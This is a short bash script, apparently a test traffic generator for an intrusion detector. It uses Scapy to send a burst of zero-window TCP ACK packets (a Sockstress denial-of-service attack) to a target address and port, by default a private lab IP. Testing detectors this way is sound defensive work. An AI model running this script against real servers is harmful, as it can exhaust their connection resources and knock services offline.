#!/bin/bash
# Sockstress — triggers sockstress detector (zero-window ACK packets)
# Sends ACK packets with window size 0 to exhaust server TCB
TARGET="${1:-172.28.0.20}"
PORT="${2:-80}"
COUNT="${3:-50}"
python3 -c "
from scapy.all import *
pkts = [IP(dst='$TARGET')/TCP(sport=12345, dport=$PORT, flags='A', window=0, seq=1000+i) for i in range($COUNT)]
send(pkts, verbose=False)
"
